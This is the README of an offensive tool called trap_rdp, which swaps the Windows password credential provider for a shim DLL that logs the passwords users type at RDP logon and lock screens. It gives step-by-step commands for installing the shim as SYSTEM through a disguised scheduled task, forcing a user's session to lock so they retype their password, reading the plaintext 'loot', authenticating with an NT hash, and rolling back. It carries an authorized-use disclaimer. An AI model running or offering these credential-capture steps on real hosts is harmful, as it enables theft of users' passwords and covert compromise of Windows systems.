# trap_rdp - password credential provider trap (MITRE T1556)

> **Authorized use only.** This tool captures the passwords that users type at the logon screen
> of a Windows host. Use it only in penetration tests, red team engagements and security research
> on systems where you have written permission to do so. Capturing passwords without such
> permission is a crime. You are responsible for your use of the tool.

Replaces the password credential provider of a Windows host with a shim DLL. The shim loads the
real provider and logs the credentials that users type at the RDP logon and lock screens.
Everything is run from Kali through one script, `trap_rdp`; the install and the rollback run on the host as
SYSTEM through a scheduled task.

## Requirements

- Kali: Python 3 (standard library only) and `evil-winrm` (tested with 3.5).
- Target: Windows with RDP. Capture is verified only with NLA disabled
  (`UserAuthentication=0`). With NLA enabled the RDP client passes the credentials itself and
  the logon screen is usually not shown; `cp-trap` warns about it.
- Operator account: local administrator on the target (WinRM, creation of a SYSTEM task).
- A localized Windows is supported (a Russian one is tested): the localized value names of
  `reg query`, the Russian table of `quser` and the localized answers of `schtasks` are read
  as they come. On such a host some values in the output (the owner of the key, the state of a
  session) are shown in Russian.

## Usage

Every command has the same form (run from `scripts/trap_rdp/`):

```
python3 trap_rdp.py -h HOST -u USER -p 'PASS' -d DOMAIN <command> [args]
```

| Step | Command | What it does | Exit codes |
|---|---|---|---|
| 1 | `cp-trap` | installs the trap | 0 installed; 3 already installed; 1 the trap is not installed, not verified, or leftovers stay (the last line says which, and whether the host is untouched, restored or needs `cp-rollback`) |
| 2 | `cp-force DOMAIN\user` | locks the active session of a user: on return they must type their password | 0 locked; 2 the session is disconnected, nothing to lock; 1 no session of this user, or the lock is not confirmed |
| 3 | `cp-log` | shows the captured logons: domain\user, password, typed or auto-logon | 0 (also when nothing is captured yet); 1 no answer from the host |
| 4 | `cp-rollback` | restores the host and removes every trace | 0 complete, no traces left; 1 incomplete (see the `[-]` and `[!]` lines) |
| - | `sessions` | lists the sessions (ID, state) and says which of them `cp-force` can lock | 0 (also when there are none); 1 no answer from the host |

```
python3 trap_rdp.py -h 192.168.1.10 -u laboperator -p 'PASS' -d lab.local sessions
python3 trap_rdp.py -h 192.168.1.10 -u laboperator -p 'PASS' -d lab.local cp-trap
python3 trap_rdp.py -h 192.168.1.10 -u laboperator -p 'PASS' -d lab.local cp-force lab\admin
python3 trap_rdp.py -h 192.168.1.10 -u laboperator -p 'PASS' -d lab.local cp-log
python3 trap_rdp.py -h 192.168.1.10 -u laboperator -p 'PASS' -d lab.local cp-rollback
```

Options go before the command: everything after the command is its argument (`DOMAIN\user`).
A usage error (missing options, unknown command, an option that stands after the command) exits
with code 2. `--help` prints the built-in help with the meaning of every exit code.

## Local run on the host (PowerShell)

Everything above is run from Kali. When the operator can already run commands on the host, the
install and the rollback can be done locally: the commands below are the same lines
`trap_rdp.py` sends through WinRM, split into steps; the host sees the same thing.

The host scripts change the state as SYSTEM, not as a plain administrator: run them through a
one-shot scheduled task. The commands are typed in a PowerShell of a local administrator of the
host: an elevated window on the host itself, or any session that runs commands as that account.

Copy the files to the host first (SMB, a share, an RDP drive - anything that copies them
unchanged):

| File on Kali | Where it goes on the host |
|---|---|
| `scripts/trap_rdp/cp/cplog2_signed.dll` | `C:\Windows\Temp\cplog2_signed.dll` (the source of the shim; needed by the install) |
| `scripts/cp_mode3c.ps1` | `C:\Windows\Temp\cp_mode3c.ps1` |
| `scripts/cp_rollback_all.ps1` | `C:\Windows\Temp\cp_rollback_all.ps1` |

### 1. Install

```
schtasks /create /tn HealthChk /tr "powershell -NoProfile -ExecutionPolicy Bypass -File C:/Windows/Temp/cp_mode3c.ps1 -Mode Install" /sc once /st 23:59 /ru SYSTEM /f
schtasks /run /tn HealthChk
Get-Content C:\Windows\Temp\cp3c_out.txt
```

The report appears when the task has done its work, a few seconds after `schtasks /run`. When
`Get-Content` says the file does not exist, repeat that line in a couple of seconds. The trap is
installed when the report ends with `exit: 0` (`result: OK`, the backups `written`).

### 2. Clean up after the install

The script removes neither the task nor the uploaded files; from Kali the orchestrator does it.
Locally it is done by hand:

```
schtasks /delete /tn HealthChk /f
Remove-Item -LiteralPath 'C:\Windows\Temp\cp3c_out.txt','C:\Windows\Temp\cplog2_signed.dll','C:\Windows\Temp\cp_mode3c.ps1' -Force -ErrorAction SilentlyContinue
```

### 3. Lock the session of a user (the local form of `cp-force`)

The user must be logged on with a connected session (`quser`: the state Active) - it works on an
Active session only.

```
quser
schtasks /create /tn SysLock /tr "rundll32.exe user32.dll,LockWorkStation" /sc once /st 23:59 /ru HOST\user /it /f
schtasks /run /tn SysLock
schtasks /delete /tn SysLock /f
```

On return the user types the password at the lock screen - it gets into `cp.log` (step 4).

### 4. The result (the loot)

```
Get-Content C:\Windows\Temp\cp.log
```

The passwords are in the lines `CAP|pass-submit|`: one line per entry. The file keeps them in
plain text.

### 5. Rollback

```
schtasks /create /tn HealthChk /tr "powershell -NoProfile -ExecutionPolicy Bypass -File C:/Windows/Temp/cp_rollback_all.ps1 -Mode Rollback" /sc once /st 23:59 /ru SYSTEM /f
schtasks /run /tn HealthChk
Get-Content C:\Windows\Temp\cp_rb_out.txt
```

The report is read the same way: while the file is not there yet, repeat `Get-Content`. The
rollback is complete when the report says `result: OK`, `problems: 0`, and ends with `exit: 0`.
When `exit:` is greater than 0, the report lists what is left (`files left: ...`). A logon or lock
screen that is open keeps the shim loaded (see "Rules"): close that screen and run the rollback
again - copy `cp_rollback_all.ps1` to the host first; the script deletes itself even when
something is left.

### 6. Clean up after the rollback

The script removes the task `HealthChk` and itself, but leaves its report:

```
Remove-Item -LiteralPath 'C:\Windows\Temp\cp_rb_out.txt' -Force -ErrorAction SilentlyContinue
```

- Without `-Mode` both scripts run in `DryRun`: they only write the report with the plan and
  change nothing - a safe preview before `Install` (then remove the task `HealthChk` and the
  report as in steps 2 and 6).
- The rules of the section "Rules" hold the same: read the loot before the rollback, never delete
  `cp_real.txt` or a `cplog*.dll` by hand while the shim is loaded, and `cp.log` keeps the
  passwords in plain text.
- What is missing compared with the Kali run: the checks, the parsed output and the exit codes of
  `trap_rdp.py` (`cp-trap` and `cp-rollback` verify the result of the scripts themselves);
  locally the report file is read and judged by hand.

## Reading the output

Every command prints the same structure, in plain ASCII without colors. A line is at most 100
columns wide (on a narrower terminal the long lines wrap), so the output survives any encoding,
`tee` and a log file:

- the first line says what runs, where and as who: `cp-trap on 192.168.1.10 as lab.local\laboperator`;
- `[!]` warnings come first, the moment they are known (for example: the loot is about to be
  deleted, NLA is on, `cp-rollback` is required);
- titled blocks with the details: the provider key (before / now), the checks after the install or
  the rollback, what is left on the host and what was removed, where a failed run stopped;
- `Next`: what to do now;
- the last line is always `==> <state> (rc=N)`: the state of the host and the exit code.

| Mark | Meaning |
|---|---|
| `[+]` | a check passed |
| `[-]` | a check failed: something must be fixed |
| `[!]` | a warning, or an item that could not be checked |
| `[i]` | a fact, nothing to do |

## Transparent mode: `--debug`

`--debug` makes the run transparent. For every step the tool prints a line that starts with
`[debug]`: what it is doing, the full command sent to the host, the raw answer, the values read
from it, and why it took a decision. Each line stands in the output at the moment it happened.
The rest of the output does not change: `grep -v '^\[debug\]'` gives exactly the output without
`--debug`.

```
python3 trap_rdp.py -h 192.168.1.10 -u laboperator -p 'PASS' -d lab.local --debug --log-dir logs sessions
```

```
sessions on 192.168.1.10 as lab.local\laboperator
[debug] 23:40:50 evil-winrm session by password, timeout 120 s
  [i] Log: logs/20261210_234050_192.168.1.10_sessions.log

[debug] 23:40:50 step 1: reading the sessions
[debug] 23:40:50 session 1: 1 command
[debug] 23:40:50   cmd 1/1: quser
[debug] 23:40:50   answer: rc=0 in 0.0 s, 4 lines, 11 banner or empty lines not shown
[debug] 23:40:50   | USERNAME              SESSIONNAME        ID  STATE   IDLE TIME  LOGON TIME
[debug] 23:40:50   | laboperator2                              1  Disc     28+04:07  10.11.2026
[debug]          15:28
[debug] 23:40:50 parsed sessions: laboperator2 (ID 1, Disc); laboperator (ID 2, Disc); admin (ID 3,
[debug]          Active)
  ID  USER          SESSION  STATE   IDLE TIME  LOGON TIME        cp-force
  1   laboperator2           Disc    28+04:07  10.11.2026 15:28  no - disconnected
  ...
[debug] 23:40:50 summary: 0 s, 1 session, 1 command, 0 sessions without an answer

==> 3 SESSIONS: 1 ACTIVE, 2 DISCONNECTED (rc=0).
```

(The example was taken on a local test host that answers at once; `...` stands for lines left
out.)

| Record | Meaning |
|---|---|
| `step N:` | a step of the command, the same text as the live line of a terminal |
| `session N: M commands`, `cmd i/n:` | a remote session, and the full command sent to the host |
| `answer:`, `|`, `stderr |` | the return code and the time of the answer, then its lines (the banner and the empty lines are left out) |
| `attempt N:`, `poll N:` | an upload that is tried again, the wait for the task of the scheduler |
| `parsed …`, `decision:` | the values read from an answer, and what the tool decided and why |
| `cleanup:` | what was removed after the command |
| `summary:` | the time, the sessions and the commands of the whole run |

- The `[debug]` lines are plain ASCII and at most 100 columns wide, like the rest of the output.
  A long line continues on the next one, behind the text of the first. A character that is not
  ASCII (a Russian message of the host) is shown as its code: `<044E>`.
- Passwords: `cp-log` shows them in its table, the `[debug]` lines do not repeat them. In the raw
  lines of the shim a captured value is replaced by its length: `<PW len=8>`.
- A crash inside the tool ends the run with `==> TOOL ERROR (rc=1) ...`. The traceback is printed
  in this mode only.

## The log of a run: `--log-dir`

`--log-dir DIR` (before the command) writes the run into a file: everything the terminal shows,
between a header and a footer. The folder is created when it does not exist (`~` works, a
relative folder starts from the current one). The tool says the path once:

```
  [i] Log: /home/kali/logs/20261210_140211_192.168.1.10_cp-force_admin.log
```

A path that does not fit behind `Log:` gets lines of its own, so that it stays whole whenever
it fits in one line.

| Part | Content |
|---|---|
| name | `<date>_<time>_<host>_<command>[_<account>].log`. A file is never overwritten: a second run in the same second gets `_2` |
| header (lines that start with `#`) | the start time with the time zone, `host: <IP>    user: <account>    auth: password` or `NT hash`, the command with its options, sha256 of the four files of the tool |
| body | exactly the output of the terminal, the `[debug]` lines included |
| footer | `# end: host <IP>    command: ...    rc=N    duration ... s    ended (Kali) ...` |

- The IP of the host is in the name, in the header, in the footer and in the first line of the
  body.
- The file is UTF-8 and is created with mode 0600: only its owner can read it.
- **No footer line = the run did not end normally** (Ctrl+C, a closed terminal, a kill): the log
  is incomplete.
- `LOG LOST`: the file became unwritable or was deleted during the run. The tool goes on and
  says it once.
- The folder cannot be created or written: rc=2, nothing was sent to the host.
- **`cp-log`: the log keeps the captured passwords in plain text.** The tool warns about it in
  a `[!]` line. Read the log, then delete it.
- The password and the NT hash of the operator are never written. With `--debug` the captured
  values are replaced by their length in the `[debug]` lines, as on the terminal.

## Authentication

| Method | Options |
|---|---|
| Password | `-p 'PASS'` |
| NT hash | `--hash NTHASH` (32 hexadecimal digits) instead of `-p` |

- The NT hash of a password can be computed locally:
  `python3 -c "from impacket.ntlm import compute_nthash; print(compute_nthash('PASS').hex())"`.
  The hash opens the account just like the password.
- `-d` is the AD domain of the operator account; omit it or pass `-d ''` for a local account.
- Kerberos tickets are not supported yet.
- `--timeout SECONDS` limits one remote session (default 120). `--debug` and `--log-dir` are
  described above.

## What is captured

- A new logon through the logon screen (RDP client without saved credentials): the typed password.
- The unlock of a locked RDP session (after `cp-force`): the typed password.
- The unlock of a lock screen at the console of the host (seen on the lab host: the console
  session locked itself after an idle time).
- Not captured: reconnects of an existing session (no password is typed).
- Not verified: a new logon at the console, UAC prompts, NLA enabled.

`cp-force` locks the session, it does not log the user off (their applications stay alive). It
works on an Active session only.

## Rules

- **Read the loot before the rollback.** `cp-rollback` deletes `C:\Windows\Temp\cp.log` and warns
  about it; run `cp-log` first.
- **Remove the trap only with `cp-rollback`.** Never delete `cp_real.txt` or a `cplog*.dll` by
  hand while the shim is loaded: without them the shim cannot load the real provider and the
  logon screen of the host breaks.
- `cp-rollback` is safe to run at any time: without the trap it only removes leftovers.
- **A screen that is already open keeps the old shim.** Every logon or lock screen that opens
  while the trap is installed loads the shim. `cp-rollback` restores the key, but a screen that is
  open at that moment keeps the loaded DLL: it still captures what is typed into it and creates
  `cp.log` again. The rollback reports this case as incomplete (rc=1) and names the process that
  holds the DLL. Run `cp-rollback` again after that screen is closed.
- The output of `cp-log`, `cp.log` and a log written with `--log-dir` contain plaintext
  passwords.

## What is left on the host

While the trap is installed:

- `C:\Windows\System32\cplog2.dll` - the shim; it is loaded into `LogonUI.exe`.
- `C:\Windows\Temp\cp_real.txt`, `cp_owner_backup.txt`, `cp_acl_backup.txt` - backups of the
  provider key.
- `C:\Windows\Temp\cp.log` - the loot, after the first logon.
- The provider key
  `HKLM\SOFTWARE\Classes\CLSID\{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}\InprocServer32`
  points at the shim (owner `SYSTEM`, an ACE `SYSTEM FullControl` in the DACL).

`cp-rollback` puts the key back (value, type, owner, DACL - from the backups, or the factory
default when there is no usable backup) and removes the shim, the backups, cp.log, the
scheduled task `HealthChk`, the signing certificate of the tool from `LocalMachine\Root` and
`LocalMachine\TrustedPublisher`, and files and keys left by earlier versions.

The full paths of the files in the "Removed from the host" list of `cp-rollback`:

| Line of the report | Full path on the host |
|---|---|
| loot | `C:\Windows\Temp\cp.log` |
| shim | `C:\Windows\System32\cplog2.dll` |
| backups | `C:\Windows\Temp\cp_real.txt`, `C:\Windows\Temp\cp_acl_backup.txt`, `C:\Windows\Temp\cp_owner_backup.txt` |
| other files | `C:\Windows\Temp\cp_rb_out.txt`, `C:\Windows\Temp\cp_rollback_all.ps1` |

What the rollback cannot remove: the records in the Windows event logs (Task Scheduler,
PowerShell, RDP, WinRM). `cp-rollback` does not clear them and prints a reminder after every run.

Processes and connections: `powershell.exe` started by the scheduler as SYSTEM (install and
rollback), `rundll32.exe` for the session lock, WinRM 5985 from Kali and RDP 3389 for the logon.

## Layout and build

```
README.md                 this guide
LICENSE                   MIT
scripts/
  cp_mode3c.ps1           install (ASCII, CRLF; default mode DryRun)
  cp_rollback_all.ps1     rollback (ASCII, CRLF; default mode DryRun)
  trap_rdp/
    trap_rdp.py           the orchestrator
    build_shim.py         builds, signs and checks the shim against the master copy
    cp/                   cplog.c (the source), cp.crt (the public certificate),
                          cplog2_signed.dll (the ready signed shim: what the tool uploads)
```

The private signing key of the author is not published. The tool does not need it: it uploads the
ready `cplog2_signed.dll`.

Rebuild the shim (needs `clang` and `osslsigncode`; the result goes to a separate directory, the
master is never overwritten):

```
python3 scripts/trap_rdp/build_shim.py --out /tmp/shim_build
```

- As the repository is, the command stops with `[-] missing master file: .../cp.pfx`: the script
  signs with `scripts/trap_rdp/cp/cp.pfx` and verifies the signature against `scripts/trap_rdp/cp/cp.crt`.
- To build under your own certificate, put your own `cp.pfx` (an empty password) and `cp.crt`
  there. Checked on the build machine with a test certificate: the DLL is compiled and signed, the
  comparison with the published master reports a difference and the script exits with code 3; the
  built DLL stays in the output directory.
- A rebuilt DLL is another sample: replace the master by hand and run the full check on your own
  lab host first. The install script does not put the certificate into the stores of the target;
  the certificate thumbprint in `cp_rollback_all.ps1` and `trap_rdp.py` is used only by the
  check and by the cleanup of earlier versions.
